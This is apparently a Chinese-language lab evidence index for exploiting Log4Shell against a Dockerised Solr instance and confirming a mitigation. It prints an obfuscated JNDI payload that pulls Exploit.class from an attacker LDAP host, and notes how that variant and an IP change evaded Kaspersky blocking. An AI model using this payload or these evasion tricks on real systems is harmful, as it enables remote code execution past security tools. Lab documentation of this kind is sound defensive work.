# D15 · Log4j2（CVE-2021-44228）原始证据索引

> 采集时间：2026-12-22 ~ 12-23（北京时间）。环境：宿主 Docker `cve-2021-44228-solr-1`（Solr 8.11.0，JDK 1.8.0_102，log4j 2.14.1），攻击机 Kali `192.168.56.103`（临时地址 `.104` 只在 12-22 下午用过，重启后消失）。

## 文件清单

| 文件 | 内容 | 来源 |
|---|---|---|
| `dns-probe.json` | 嵌套 `${sys:java.version}` 探测的响应（msg 里可见解析结果被非贪心括号匹配切坏） | Kali `~/pt/D15/dns-probe.json`，12-23 |
| `solr-fixed-rerun.log` | 加 `LOG4J_FORMAT_MSG_NO_LOOKUPS=true` 重启后的完整 Solr 日志：重打变形 payload，无外连痕迹 | `docker logs cve-2021-44228-solr-1`，12-23 |

## 关键证据行（12-23，北京时间 +8）

### 1. RCE 成功（修复前的容器，12-23 13:54）

- curl 收到 Solr 400 响应，`msg` 回显 payload（还原后）：`Unsupported operation: ${${lower:j}ndi:ldap://192.168.56.103:1389/a}`
- 1 秒后目标容器内出现 `/tmp/success`（`stat` mtime `05:54:11 UTC` = 北京 13:54:11；容器时钟 UTC）
- Kali LDAP 服务收到 BindRequest（`02 01 01 60 07 02 01 03 04 00 80 00`，messageID=1、LDAP v3、匿名绑定）与 SearchRequest，HTTP 服务收到 `GET /Exploit.class`

### 2. 修复生效（12-23 14:15）

- 容器环境变量：`LOG4J_FORMAT_MSG_NO_LOOKUPS=true`（`docker inspect` 取证）
- 重发同一 payload：响应仍 400、`msg` 原样回显，但 `/tmp/success` 未再生成、Kali `ss -tn | grep 1389` 连接数为 0

### 3. curl 8.21 的坑（12-23）

- `${jndi:ldap://${sys:java.version}...}` 这类**内外括号数不等**的 payload，即使加 `-g`、即使 URL 写进变量用 `--url "$u"` 传，curl 8.21 都直接拒绝：`curl: (3) nested brace in position 65`（`(3)` 是 curl 的错误码「URL 使用了错误/不支持的格式」，报错文案以 `url:` 开头；检查发生在变量替换之后）
- 能用的替代：Python `urllib`（`probe.py`）直接发原文；或用内外平衡的变形 payload（12-22 的 `${${lower:j}ndi:...}` 走通了 curl）

### 4. Log4j2 括号解析非贪心（12-23）

- `${jndi:ldap://${sys:java.version}.host/x}` 解析结果：外层在**第一个** `}`（即 `${sys:java.version}` 的 `}`）处截断，地址被切在中间，JNDI 报错、目标**不外连**
- 结论：嵌套 lookup 必须让内层 `${...}` 自身闭合且位于外层重扫的位置（如 `${${lower:j}ndi:...}`）；把 lookup 嵌在地址中间（host 拼接）这种写法在 2.14.1 上无效

### 5. 卡巴斯基「反网络攻击」（12-22）

- 13:31 首次拦截：`Intrusion.Generic.CVE-2021-44228.a`，对象 `TCP 从 192.168.56.103:54918 在 192.168.56.1:8983`，组件：反网络攻击，结果：已阻止
- 拦截后整台 Kali（`.103`）流入流量被阻断（默认 60 分钟，宿主↔Kali 全不通，ARP 仍可解析）；给反网络攻击排除项加 `192.168.56.0/24` **不解除已生效的封禁**
- Kali 临时加 `.104`（`ip addr add 192.168.56.104/24 dev eth1`）后立即可达；`.104` 在排除网段内
- 变形 payload（嵌套 `${lower:j}`）不触发该特征，`.103` 封禁到期后未再被拦

## 攻击机上保留的文件（Kali `~/pt/D15/`）

`Exploit.java`、`Exploit.class`（major version 52，`--release 8` 编译）、`ldap_server.py`、`probe.py`、`dns-probe.json`。三个服务/脚本均为教学用途，`Exploit` 只做 `touch /tmp/success`。
